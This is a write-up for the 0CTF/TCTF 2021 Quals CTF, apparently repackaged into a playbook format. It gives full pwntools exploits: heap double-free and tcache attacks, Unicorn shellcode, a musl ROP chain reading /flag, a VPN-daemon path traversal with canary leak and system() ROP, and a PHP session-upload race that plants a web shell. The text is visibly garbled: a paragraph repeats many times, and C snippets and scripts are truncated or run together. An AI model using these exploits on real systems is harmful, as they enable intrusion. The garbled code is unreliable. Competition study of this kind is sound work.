# 0CTF/TCTF 2021 Quals Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69F682E0F7EA1AED`
> Repository: r3kapig/writeup
> Original path: 20210706-0ctf-quals/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20210706-0ctf-quals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 20210706 0 CTF Quals
**Difficulty:** 

## Description

漏洞点在mutate seed函数中 这里的realloc函数的size，也就是seedssz[index]可以为0 跟进去ida看一下utilrealloc逻辑 这里如果len是0，realloc返回值为0，他再次free就会有个直接的doublefree。 这里注意一下，由于put_debug_info函数会调用localtime相关的函数，第一次调用的时候会打开localtime文件，会调用一个strdup，所以会把上面free掉的chunk拿来用，所以第一次不会触发doublefree，同时他也会把堆地址信息打印出来。 在第二次utilrealloc(ptr,0)的时候就会触发doublefree了，这里面是0x20大小的chunk，tcache直白的doublefree会报错，需要改他的key字段才行，但是现在还没有uaf。 这里需要利用fuzz函数： 可以看到如果第一个字节为0或者9就会改变buf中的内容。在主函数中是开启一个线程的方式调用的。 所以说思路就是利用这个race condition来修改key字段，达到uaf效果。 最开始的思路是先输入个0或者9，然后通过mutate变异，给他size弄成0.后来在调试的时候发现如果size是0了，会出一个noinput异常，不会触发doublefree。 所以改变一下思路，我们先free一个结尾是0x30（也就是字符0）的chunk放到tcache中，然后我们第一次free后fd就被写入了这个地址，然后这时候子线程就会改变fd以及后面的key值，第二次free时候就有uaf了。 有了uaf后就是个极其简单的堆题目了，

## Concept

漏洞点在mutate seed函数中 这里的realloc函数的size，也就是seedssz[index]可以为0 跟进去ida看一下utilrealloc逻辑 这里如果len是0，realloc返回值为0，他再次free就会有个直接的doublefree。 这里注意一下，由于put_debug_info函数会调用localtime相关的函数，第一次调用的时候会打开localtime文件，会调用一个strdup，所以会把上面free掉的chunk拿来用，所以第一次不会触发doublefree，同时他也会把堆地址信息打印出来。 在第二次utilrealloc(ptr,0)的时候就会触发doublefree了，这里面是0x20大小的chunk，tcache直白的doublefree会报错，需要改他的key字段才行，但是现在还没有uaf。 这里需要利用fuzz函数： 可以看到如果第一个字节为0或者9就会改变buf中的内容。在主函数中是开启一个线程的方式调用的。 所以说思路就是利用这个race condition来修改key字段，达到uaf效果。 最开始的思路是先输入个0或者9，然后通过mutate变异，给他size弄成0.后来在调试的时候发现如果size是0了，会出一个noinput异常，不会触发doublefree。 所以改变一下思路，我们先free一个结尾是0x30（也就是字符0）的chunk放到tcache中，然后我们第一次free后fd就被写入了这个地址，然后这时候子线程就会改变fd以及后面的key值，第二次free时候就有uaf了。 有了uaf后就是个极其简单的堆题目了，

## Objective

Reproduce the documented solution for 0CTF/TCTF 2021 Quals Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- how2mutate
- how2mutate (command 2)
- how2mutate (command 3)
- uc_masteeer

## Tools

netcat, python, pwntools, gdb, file, z3

## Phases

### analysis: how2mutate

漏洞点在mutate seed函数中 这里的realloc函数的size，也就是seedssz[index]可以为0 跟进去ida看一下utilrealloc逻辑 这里如果len是0，realloc返回值为0，他再次free就会有个直接的doublefree。 这里注意一下，由于put_debug_info函数会调用localtime相关的函数，第一次调用的时候会打开localtime文件，会调用一个strdup，所以会把上面free掉的chunk拿来用，所以第一次不会触发doublefree，同时他也会把堆地址信息打印出来。 在第二次utilrealloc(ptr,0)的时候就会触发doublefree了，这里面是0x20大小的chunk，tcache直白的doublefree会报错，需要改他的key字段才行，但是现在还没有uaf。 这里需要利用fuzz函数： 可以看到如果第一个字节为0或者9就会改变buf中的内容。在主函数中是开启一个线程的方式调用的。 所以说思路就是利用这个race condition来修改key字段，达到uaf效果。 最开始的思路是先输入个0或者9，然后通过mu

```c
void mutate_seed() {
    char buf[16];
    printf("index: ");
    read(0, buf, 4);
    if (buf[0]>='0' && buf[0]size = seedssz[idx];
            memcpy(run.dynfile->data, seeds[idx], seedssz[idx]);
            mangle_mangleContent(&run, 1);
            seedssz[idx] = run.dynfile->size;
            seeds[idx] = util_Realloc(seeds[idx], seedssz[idx]);
            memcpy(seeds[idx], run.dynfile->data, seedssz[idx]);
        }
    }
}
```

### analysis: how2mutate (command 2)

漏洞点在mutate seed函数中 这里的realloc函数的size，也就是seedssz[index]可以为0 跟进去ida看一下utilrealloc逻辑 这里如果len是0，realloc返回值为0，他再次free就会有个直接的doublefree。 这里注意一下，由于put_debug_info函数会调用localtime相关的函数，第一次调用的时候会打开localtime文件，会调用一个strdup，所以会把上面free掉的chunk拿来用，所以第一次不会触发doublefree，同时他也会把堆地址信息打印出来。 在第二次utilrealloc(ptr,0)的时候就会触发doublefree了，这里面是0x20大小的chunk，tcache直白的doublefree会报错，需要改他的key字段才行，但是现在还没有uaf。 这里需要利用fuzz函数： 可以看到如果第一个字节为0或者9就会改变buf中的内容。在主函数中是开启一个线程的方式调用的。 所以说思路就是利用这个race condition来修改key字段，达到uaf效果。 最开始的思路是先输入个0或者9，然后通过mu

```c
void add_seed() {
    int i=0;
    while (i0 && sz<0x8000) {
            printf("content: ");
            seeds[i] = util_Calloc(sz);
            read(0, seeds[i], seedssz[i]);
        }
    }
}
```

### analysis: how2mutate (command 3)

漏洞点在mutate seed函数中 这里的realloc函数的size，也就是seedssz[index]可以为0 跟进去ida看一下utilrealloc逻辑 这里如果len是0，realloc返回值为0，他再次free就会有个直接的doublefree。 这里注意一下，由于put_debug_info函数会调用localtime相关的函数，第一次调用的时候会打开localtime文件，会调用一个strdup，所以会把上面free掉的chunk拿来用，所以第一次不会触发doublefree，同时他也会把堆地址信息打印出来。 在第二次utilrealloc(ptr,0)的时候就会触发doublefree了，这里面是0x20大小的chunk，tcache直白的doublefree会报错，需要改他的key字段才行，但是现在还没有uaf。 这里需要利用fuzz函数： 可以看到如果第一个字节为0或者9就会改变buf中的内容。在主函数中是开启一个线程的方式调用的。 所以说思路就是利用这个race condition来修改key字段，达到uaf效果。 最开始的思路是先输入个0或者9，然后通过mu

```c
void *__fastcall util_realloc(void *ptr, size_t len)
{
  void *v2; // r12

  v2 = realloc(ptr, len);
  if ( !v2 )
  {
    if ( (unsigned int)magic > 1 )
      put_debug_info(2u, "util_Realloc", 0x4Bu, 1, "realloc(%p, %zu)", ptr, len);
    free(ptr);
  }
  return v2;
}
```

### analysis: uc_masteeer

通过分析MAIN，得到程序基本流程如下： 3个功能的菜单：1. admin test/2. user test/3. patch data admin test ：跳到CODE+0x1000的位置执行代码 user test ：跳到CODE+0x1000的位置执行代码 patch data：对任意地址写0xff以内字节的数据 admin test和user test看起来一样，但是不同点在于之前的admin_hook， admin_offset的值就是0xdeadbeef066，所以当执行到这里的时候，会发生ADMIN被拷贝到CODE+0x1000然后再去执行，而user test则是直接跳到CODE+0x1000的位置执行。 0xdeadbeef066会触发admin_hook，ADMIN被拷贝到CODE+0x1000，同时is_admin=True，然后程序跳到CODE+0x1000执行 0xdeadbef0028的时候，如果is_admin=True，那么可以触发hook_mem_access，但是地址不可控，同时执行之后is_admin=False 所以我们需要做的事情就是既要

```python
from pwn import *

context.log_level = "debug"
context.arch = "amd64"
context.os = "linux"

IP, PORT = "{target_ip}", 10087

p = remote(IP, PORT)

def patch_data(addr, size, data):
    p.sendlineafter("?: \x00", "3")
    p.sendafter("addr: \x00", p64(addr))
    p.sendafter("size: \x00", p64(size))
    p.sendafter("data: \x00", data)

my_code = b"\x90"
p.send(my_code)

CODE = 0xdeadbeef000
STACK = 0xbabecafe000
patch_data(STACK, 8, p64(CODE))

p.sendlineafter("?: \x00", "1")

patch_data(STACK, 8, p64(CODE+0x1000))
ADMIN = b'\xb9\x10\x00\x00\x00\x48\x8d\x15\x37\x00\x00\x00\x31\xc0\xbe\x01\x00\x00\x00\xbf\x01\x00\x00\x00\x48\x83\xec\x08\xe8\x5f\x00\x00\x00\x48\x8d\x05\x2b\x00\x00\x00\x48\xa3\x33\xe2\xaf\xec\xab\x0b\x00\x00\x48\x83\xc4\x08\x48\xbf\x00\xe0\xaf\xec\xab\x0b\x00\x00\xff\x67\x08\x49\x6d\x61\x67\x69\x6e\x61\x74\x69\x6f\x6e\x20\x69\x73\x20\x00\x6b\x33\x33\x6e\x6c\x61\x62\x65\x63\x68\x6f\x20\x27\x6d\x6f\x72\x65\x20\x69\x6d\x70\x6f\x72\x74\x61\x6e\x74\x20\x74\x68\x61\x6e\x20\x6b\x6e\x6f\x77\x6c\x65\x64\x67\x65\x2e\x27\x00\x48\x89\xf8\x48\x89\xf7\x48\x89\xd6\x48\x89\xca\x4d\x89\xc2\x4d\x89\xc8\x4c\x8b\x4c\x24\x08\x0f\x05\xc3'.ljust(0x1000, b'\xf4')
payload = ADMIN[:0x53] + b"k33nlab/readflag\x00"
patch_data(CODE+0x1000, len(payload), payload)

p.sendlineafter("?: \x00", "2")

p.interactive()
# <REDACTED_FLAG>
```

**Expected:** lea    rax, [k33nlab/readflag's address]
movabs    qword ptr [0xbabecafe233], rax
...
0xdeadbeef087:    movabs    rdi, 0xbabecafe000
0xdeadbeef091:    jmp    qword ptr [rdi]

### analysis: uc_goood

基本流程和uc_masteeer一致，有一些关键地方做了修改： CODE+0x800的位置是不可写的位置，所以之前uc_masteeer的方法失效了，不过我们要做的依然是既要触发0xdeadbeef066处的admin_hook，但是又不能让程序执行到0xdeadbef0028的位置 这里是用汇编错位执行的操作，注意到： 所以0xdeadbeef066和0xdeadbeef067都可以触发admin_hook，我们可以输入下面的code，然后利用user test功能跳转过去，之后程序会跳到0xdeadbeef067 我这里在代码中加入了很笨的hook代码来观察RIP和RSP，来确保程序真的跳了过去 接下来来看看从0xdeadbeef066和0xdeadbeef067执行的区别： 0xdeadbeef066: 0xdeadbeef067: 看到指令发生了变化，让我们拥有了向一个相对可控的地址写入一个不可控字节的能力 同时在admin_hook里加一个print，也可以看到的确执行了admin_hook，所以我们获得了admin_hook将ADMIN代码拷贝到CODE+0x1000之后，

```python
def ctf_hook(uc, address, size, user_data):
    rsp = uc.reg_read(UC_X86_REG_RSP)
    rip = uc.reg_read(UC_X86_REG_RIP)
    print("rip ==> 0x{:x}, rsp ==> 0x{:x}".format(rip, rsp))

uc.hook_add(UC_HOOK_CODE, ctf_hook, None, 1, 0)
```

**Expected:** - uc.mem_write(STACK, p64(CODE + 0x1000) + p64(CODE + 0x2000) + p64(CODE))
+ uc.mem_write(CODE + 0x800, p64(CODE + 0xff0) + p64(CODE + 0x2000) + p64(CODE))
...
uc.hook_add(UC_HOOK_CODE, admin_hook, None, admin_offset, admin_offset + 1)
...
mov rbx, 0xdeadbeef067;
mov qword ptr [rsp], rbx;
jmp qword ptr [rsp];

### analysis: uc_goood (command 2)

基本流程和uc_masteeer一致，有一些关键地方做了修改： CODE+0x800的位置是不可写的位置，所以之前uc_masteeer的方法失效了，不过我们要做的依然是既要触发0xdeadbeef066处的admin_hook，但是又不能让程序执行到0xdeadbef0028的位置 这里是用汇编错位执行的操作，注意到： 所以0xdeadbeef066和0xdeadbeef067都可以触发admin_hook，我们可以输入下面的code，然后利用user test功能跳转过去，之后程序会跳到0xdeadbeef067 我这里在代码中加入了很笨的hook代码来观察RIP和RSP，来确保程序真的跳了过去 接下来来看看从0xdeadbeef066和0xdeadbeef067执行的区别： 0xdeadbeef066: 0xdeadbeef067: 看到指令发生了变化，让我们拥有了向一个相对可控的地址写入一个不可控字节的能力 同时在admin_hook里加一个print，也可以看到的确执行了admin_hook，所以我们获得了admin_hook将ADMIN代码拷贝到CODE+0x1000之后，

Documented artifact:
0xdeadbeef066:    mov    ecx, 0x12
0xdeadbeef06b:    lea    rdx, [rip + 0x135]
0xdeadbeef072:    mov    esi, 1
0xdeadbeef077:    xor    eax, eax

**Expected:** - uc.mem_write(STACK, p64(CODE + 0x1000) + p64(CODE + 0x2000) + p64(CODE))
+ uc.mem_write(CODE + 0x800, p64(CODE + 0xff0) + p64(CODE + 0x2000) + p64(CODE))
...
uc.hook_add(UC_HOOK_CODE, admin_hook, None, admin_offset, admin_offset + 1)
...
mov rbx, 0xdeadbeef067;
mov qword ptr [rsp], rbx;
jmp qword ptr [rsp];

### analysis: uc_goood (command 3)

基本流程和uc_masteeer一致，有一些关键地方做了修改： CODE+0x800的位置是不可写的位置，所以之前uc_masteeer的方法失效了，不过我们要做的依然是既要触发0xdeadbeef066处的admin_hook，但是又不能让程序执行到0xdeadbef0028的位置 这里是用汇编错位执行的操作，注意到： 所以0xdeadbeef066和0xdeadbeef067都可以触发admin_hook，我们可以输入下面的code，然后利用user test功能跳转过去，之后程序会跳到0xdeadbeef067 我这里在代码中加入了很笨的hook代码来观察RIP和RSP，来确保程序真的跳了过去 接下来来看看从0xdeadbeef066和0xdeadbeef067执行的区别： 0xdeadbeef066: 0xdeadbeef067: 看到指令发生了变化，让我们拥有了向一个相对可控的地址写入一个不可控字节的能力 同时在admin_hook里加一个print，也可以看到的确执行了admin_hook，所以我们获得了admin_hook将ADMIN代码拷贝到CODE+0x1000之后，

Documented artifact:
0xdeadbeef067:    adc    al, byte ptr [rax]
0xdeadbeef069:    add    byte ptr [rax], al
0xdeadbeef06b:    lea    rdx, [rip + 0x135]
0xdeadbeef072:    mov    esi, 1

**Expected:** - uc.mem_write(STACK, p64(CODE + 0x1000) + p64(CODE + 0x2000) + p64(CODE))
+ uc.mem_write(CODE + 0x800, p64(CODE + 0xff0) + p64(CODE + 0x2000) + p64(CODE))
...
uc.hook_add(UC_HOOK_CODE, admin_hook, None, admin_offset, admin_offset + 1)
...
mov rbx, 0xdeadbeef067;
mov qword ptr [rsp], rbx;
jmp qword ptr [rsp];

### analysis: listbook

漏洞点： abs的漏洞，不过这次是abs8，当参数为0x80时可以uaf 利用思路： 1. 题目吧chunk大小限制死了，tacahe有double free tcache2的检测只能在small bin上做文章 2. Tcache stashing unlink+：在smallbin中先放置5个chunk，free掉一个有两个指针控制的chunk ,用另一个指针uaf 3. 2中的要求：后在不破坏fd的情况下将后放入smallbin的chunk的bk设置为目标地址-0x10。同时要令目标地址+8中的值是一个指向一处可写内存的指针。 EXP:

```python
from pwn import *
context.arch='amd64'
def cmd(c):
    p.sendlineafter(">>",str(c))def add(name='\n',c='A\n'):
    cmd(1)
    p.sendafter(">",name)
    p.sendafter(">",c)def free(idx):
    cmd(2)
    p.sendlineafter(">",str(idx))def show(idx):
    cmd(3)
    p.sendlineafter(">",str(idx))#p=process("./pwn")
p=remote("{target_ip}",20001)#context.log_level='debug'
context.terminal=['tmux','split','-h']
add()
add("\x10"*0x10)
show(0)
p.readuntil(b"\x10"*0x10)
heap=u64(p.readuntil(" ")[:-1]+b'\0\0')-(0x2a0)
log.warning(hex(heap))
free(0)
add()
add("\1\n")
add("\2\n")for x in range(7):
    add('\6\n')
free(6)
free(2)
free(0)
add('\x80\n')
show(0)
p.readuntil("=> ")
base=u64(p.readline()[:-1]+b'\0\0')-(0x7ffff7fbade0-0x7ffff7dcf000)
log.warning(hex(base))for x in range(6):
    add('\2\n')
add('\7\n')#*
for x in range(3):
    add('\6\n')for x in range(8):
     add('\4\n')for x in range(7):
    add('\3\n')
free(3)
free(4)
free(7)for x in range(6):
    add('\2\n')for x in range(3):
    add('\4\n')
    free(4)
add('\4\n')
free(0)
add('\n',p64(0x000055555555afd0-0x555555559000+heap)+p64(0x5555555592b0-0x10-0x555555559000+heap)+b'\n')
add('\2\n')
add('\0\n',b'\0'*0x18+p64(0x21)+p64(base+0x1eeb20)+b'\n')
add()
add('\0\n',b'/bin/sh\0'+p64(base+0x55410)+b'\n')
free(0)
p.interactive()
```

### analysis: babyheap2021

漏洞点： edit处大小比较有问题可以用0x80000000来造成溢出。 利用思路： 1. 先泄露因为musl堆和libc同一个base，可以通过overlap已经在使用的chunk来泄露 2. musl heap的unlink没有检查，可以链入任意地址来写 3. 写stdin之后call exit就可以触发offset =0x48和0x50的函数指针 4. 因为开了seccomp所以要orw，因为七号rbp是stdin，所以可以leave ret+rop 5. 有个坑就是reomote时候 stdin有些地方会在readflag的时候变动，可以sub rsp来绕过 Exp:

```python
from pwn import *#context.log_level='debug'
context.arch='amd64'
context.terminal=['tmux','split','-h']
def cmd(c):
    p.sendlineafter(": ",str(c))
def add(size,c='A'):
    cmd(1)
    cmd(size)
    if(size):
        p.sendlineafter(": ",c)
def edit(idx,size,c="A"*1):
    cmd(2)
    cmd(idx)
    cmd(size)
    if(size):
        p.sendlineafter(": ",c)
def free(idx):
    cmd(3)
    cmd(idx)
def show(idx):
    cmd(4)
    cmd(idx)#p=process('./pwn')
p=remote("{target_ip}",11124)
add(0x10)#0
add(0x10)#1
add(0x70)#2
add(0x10)#3
edit(0,0x80000000,b"A"*0x10+p64(0x21)+p64(0x81)+b'\0'*0x70+p64(0x81)+p64(0x21)*4+p64(0x21)[:-1])
free(1)
add(0x10)#1
show(2)p.readuntil(": ")
base=u64(p.read(8))-(0x7ffff7ffba70-0x7ffff7f4b000)
log.warning(hex(base))#0x7ffff7ffba80
add(0x50)#4
puts=0x7ffff7fa9ed0-0x7ffff7f4b000+base

add(0x10)#5689
add(0x10)#6
add(0x10)#7
add(0x10)#8
add(0x10)#9
free(6)
free(8)
victim=0x00007ffff7ffb170-0x7ffff7f4b000+base
bin_addr=0x00007ffff7ffba40-0x7ffff7f4b000+baseedit(5,0x80000000,b"A"*0x10+p64(0x21)+p64(0x20)+p64(bin_addr)+p64(victim)+p64(0x20)[:-1])
add(0x10)#6
edit(5,0x80000000,b"A"*0x10+p64(0x21)+p64(0x20)+p64(victim)+p64(bin_addr)+p64(0x20)[:-1])
add(0x10)#8
add(0x10)#10

leave=0x0000000000016992+base
yyds=0x7ffff7fa9b30-0x7ffff7f4b000+base
add10=0x0000000000078aea+base
ret=0x7ffff7f61993-0x7ffff7f4b000+base
rax=0x0000000000016a16+base
rdi=0x0000000000015291+base
rsi=0x000000000001d829+base
rdx=0x000000000002cdda+base
system=323456+base
sys=0x7ffff7f94899-0x7ffff7f4b000+base
payload=b'/flag\0\0\0'+p64(rax)+p64(2)+p64(sys)+p64(rax)+p64(0)+p64(rsi)+p64(victim-0x100)+p64(add10)+p64(leave)+p64(0xbadbabe)
test=0x0000000000078aea+base
payload+=p64(rdi)+p64(3)+p64(rdx)+p64(0x100)+p64(test)#payload+=p64(rdi)+p64(3)+p64(rsi)+p64(victim+0x10)+p64(test)
#payload+=p64(0)*2+p64(rdx)+p64(0x100)+p64(rax)+p64(1)+p64(rdi)+p64(1)+p64(sys)
payload+=p64(0)*2+p64(sys)+p64(rdi)+p64(1)+p64(rax)+p64(1)+p64(sys)
#payload=b'/bin/sh\0'+p64(rax)+p64(2)+p64(sys)+p64(rax)+p64(0)+p64(rdi)+p64(victim+0x10)+p64(add10)+p64(leave)+p64(0xbadbabe)+p64(ret)*1+p64(puts)
print(len(payload))
edit(10,0x80000000,payload)#gdb.attach(p,'b *0x7ffff7fa5c4b')
cmd(5)
p.interactive()
```

### analysis: IOA

先用urlencode绕目录穿越的过滤，读到user.txt里的用户名密码，用账号密码登录。 然后用vip bitmap操作的负数下标越界访问到bss上的内容。读master_key，改dhcp_pool，用req_vip的整数截断leak canary，在req_vip里栈溢出。 Leak坑在于远程堆layout不同

```python
from pwn import *

context.log_level = 'debug'

def login():
    p = remote('{target_ip}', 32766, ssl=True)

    content = b'name=rea1user&passwd=<REDACTED_SECRET>'
    total = len(content)
    raw = b''
    raw += b'POST /login HTTP/1.1\r\n'
    raw += b'Content-Length: ' + str(total).encode('ascii') + b'\r\n'
    raw += b'\r\n'
    raw += content

    p.send(raw)

    p.recvuntil(b'login success')
    return p

def wrap1(data):
    return p32(0xDEADBEEF) + p16(len(data) + 6, endian='big') + data

def wip(a, b, c, d):
    return p8(a) + p8(b) + p8(c) + p8(d)

def check_vip(p, val):
    p.send(wrap1(p16(3) + p32(val, endian = 'big')))
    buf = p.recvn(0xC)
    return u32(buf[-4:])

def req_vip(p, val):
    p.send(wrap1(p16(1) + p32(val, endian = 'big')))
    assert p.recvn(4) == p32(0xDEADBEEF)
    buf = p.recvn(2)
    assert p.recvn(2) == p16(1)

    sz = u16(buf, endian='big')
    buf = p.recvn(sz - 8)
    
    return buf[16:]

def kickout(p, val, key):
    p.send(wrap1(p16(4) + p32(val, endian = 'big') + key))
    buf = p.recvn(0xC)
    return u32(buf[-4:])

progbase = 0x5650d5f47000

# delta = heap abs addr - progbase
delta = 0x5650d7d95640 - progbase
print(hex(delta))

prog = ELF('./sslvpnd')

def calc_off(addr):
    off = (delta - (addr - prog.address)) * 8
    return off

key_off = calc_off(prog.sym['master_key'])

master = login()

baseip = u32(wip(172, 31, 0, 0), endian = 'big')

out = 0
for i in range(0x40):
    r = check_vip(master, baseip - key_off + i)
    out |= (r ^ 1) > j) & 1   
            b = (old[i] >> j) & 1  
            o = baseip - off + (i * 8 + j)
            if a != b:
                if a == 1 and b == 0:
                    kickout(master, o, master_key)
                else:
                    t = login()
                    req_vip(t, o)
                    tworkers.append(t)

write_buf(calc_off(0x10600), b'./getflag>/tmp/swtql')

def g(t):
    t = t[0:4][::-1] + t[4:8][::-1]
    return t

pop_rdi = progbase + 0xCAC3
ret = progbase + 0xCAC4
command = progbase + 0x10600
system_plt = progbase + (prog.plt['system'] - prog.address)
write_buf(calc_off(0x10640), g(canary) + g(p64(pop_rdi)) + g(p64(command)) + g(p64(ret)) + g(p64(system_plt)))

pad = p64(progbase)
buf = b''
buf += pad * 16 + p64(progbase + 0x10640)
buf += pad * 3 + p64(progbase + 0x10640 + 8) + p64(progbase + 0x10640 + 0x10) + p64(progbase + 0x10640 + 0x18) + p64(progbase + 0x10640 + 0x20)

write_buf(calc_off(prog.sym['dhcp_pool'] + 0x20 + 8), buf)

off = calc_off(prog.sym['dhcp_pool'] + 0x18)
write_buf(off, p32(0x19), p32(1))

req_vip(master, baseip + 10)
```

**Expected:** # leak.py
from pwn import *

debug = 0

def login() -> remote:
    if debug:
        p = remote('127.0.0.1', 443, ssl=True, level='error')
    else:
        p = remote('{target_ip}', 36717, ssl=True, level='error')
    data = 'name=rea1user&passwd=<REDACTED_SECRET>'
    packet = f'''POST /login HTTP/1.1
Content-Length: {len(data)}

{data}'''.replace('\n', '\r\n')
    p.send(packet)
    p.recvuntil('success')
    return p

def wrap(data):
    return p32(0xdeadbeef) + p16(len(data) + 6, endian='big') + data

def check_vip(p, val, pack_only=False):
    packet = wrap(p16(3) + p32(val, endian='big'))
    if not pack_only:
        p.send(packet)
        buf = p.recvn(0xC)
        return u32(buf[-4:])
    else:
        return packet

def req_vip(p, val, pack_only=False):
    packet = wrap(p16(1) + p32(val, endian='big'))
    if not pack_only:
        p.send(packet)
        buf = p.recvn(4)
        buf = p.recvn(2)
        sz = u16(buf, endian='big')
        buf = p.recvn(sz - 6)

        re

### analysis: IOA (command 2)

先用urlencode绕目录穿越的过滤，读到user.txt里的用户名密码，用账号密码登录。 然后用vip bitmap操作的负数下标越界访问到bss上的内容。读master_key，改dhcp_pool，用req_vip的整数截断leak canary，在req_vip里栈溢出。 Leak坑在于远程堆layout不同

```python
from pwn import *

context.log_level = 'debug'

p = remote('{target_ip}', 32766, ssl=True)

path = '../user.txt'
path = '../../tmp/swtql'

uri = urlencode(path).encode('ascii')
raw = b''
raw += b'''GET ''' + uri + b''' HTTP/1.1\r\n'''
raw += b'\r\n'

p.send(raw)
out = p.recvall()
out = out.partition(b'\r\n\r\n')[-1]
open('out', 'wb').write(out)
```

**Expected:** # leak.py
from pwn import *

debug = 0

def login() -> remote:
    if debug:
        p = remote('127.0.0.1', 443, ssl=True, level='error')
    else:
        p = remote('{target_ip}', 36717, ssl=True, level='error')
    data = 'name=rea1user&passwd=<REDACTED_SECRET>'
    packet = f'''POST /login HTTP/1.1
Content-Length: {len(data)}

{data}'''.replace('\n', '\r\n')
    p.send(packet)
    p.recvuntil('success')
    return p

def wrap(data):
    return p32(0xdeadbeef) + p16(len(data) + 6, endian='big') + data

def check_vip(p, val, pack_only=False):
    packet = wrap(p16(3) + p32(val, endian='big'))
    if not pack_only:
        p.send(packet)
        buf = p.recvn(0xC)
        return u32(buf[-4:])
    else:
        return packet

def req_vip(p, val, pack_only=False):
    packet = wrap(p16(1) + p32(val, endian='big'))
    if not pack_only:
        p.send(packet)
        buf = p.recvn(4)
        buf = p.recvn(2)
        sz = u16(buf, endian='big')
        buf = p.recvn(sz - 6)

        re

### analysis: 1linephp

调整 Zip 偏移，使其开头能够包含 upload_progress_ PHP_SESSION_UPLOAD_PROGRESS 上传 + 文件包含漏洞 进行条件竞争。 完整的 EXP：

```python
#encoding:utf-8
import io
import requests
import threading
from pwn import *
import os, sys

cmd = '''whoami'''

poc = '''@''' % cmd

f = open('shell.php', 'w')
f.write(poc)
f.close()

os.system('rm -rf shell.zip;zip shell.zip shell.php')

f = open('shell.zip', 'rb')
ZipContent = f.read()
f.close()

central_directory_idx = ZipContent.index(b'\x50\x4B\x01\x02')
end_central_directory_idx = ZipContent.index(b'\x50\x4B\x05\x06')

# 文件开头
file_local_header = ZipContent[:central_directory_idx]
# 核心目录
central_directory = ZipContent[central_directory_idx:end_central_directory_idx]
# 结束
end_central_directory = ZipContent[end_central_directory_idx:]

def GetHeaderOffset():
    return u32(central_directory[42:46])

def SetHeaderOffset(offset):
    return central_directory[:42] + p32(offset) + central_directory[46:]

def GetArchiveOffset():
    return u32(end_central_directory[16:20])

def SetArchiveOffset(offset):
    return end_central_directory[:16] + p32(offset) + end_central_directory[20:]

def Create(start, end):
    length = len(start)
    HeaderOffset = SetHeaderOffset(length + GetHeaderOffset())
    ArchiveOffset = SetArchiveOffset(length + GetArchiveOffset())

    NewZipContent = file_local_header + HeaderOffset + ArchiveOffset

    return NewZipContent

start = b'upload_progress_'
end = b'|a:5:{s:10:"start_time";i:1625309087;s:14:"content_length";i:336;s:15:"bytes_processed";i:336;s:4:"done";b:0;s:5:"files";a:1:{i:0;a:7:{s:10:"field_name";s:4:"file";s:4:"name";s:13:"callmecro.txt";s:8:"tmp_name";N;s:5:"error";i:0;s:4:"done";b:0;s:10:"start_time";i:1625309087;s:15:"bytes_processed";i:336;}}}'

ZipContent = Create(start, end)
f = open("shell.zip","wb")
f.write(ZipContent)
f.close()

sessid = 'callmecro'
url = 'http://{target_ip}:50081/'

def write(session):
    while True:
        f = io.BytesIO(b'a' * 1024 * 1024)
        r = session.post(url, data={'PHP_SESSION_UPLOAD_PROGRESS': ZipContent}, files={'file': ('callmecro.txt',f)}, cookies={'PHPSESSID': sessid})

def read(session):
    while True:
        r = session.post(url+'?yxxx=zip:///tmp/sess_'+sessid+'%23'+'shell', data={})
        if '@evoA yyds' in r.text:
            print(r.text.strip('@evoA yyds'))
            event.clear()
            sys.exit()

event=threading.Event()
with requests.session() as session:
    for i in range(30):
        threading.Thread(target=write,args=(session,)).start()
    for i in range(30):
        threading.Thread(target=read,args=(session,)).start()
event.set()
```

## Source

- Repository: `r3kapig/writeup`
- Path: `20210706-0ctf-quals/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20210706-0ctf-quals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
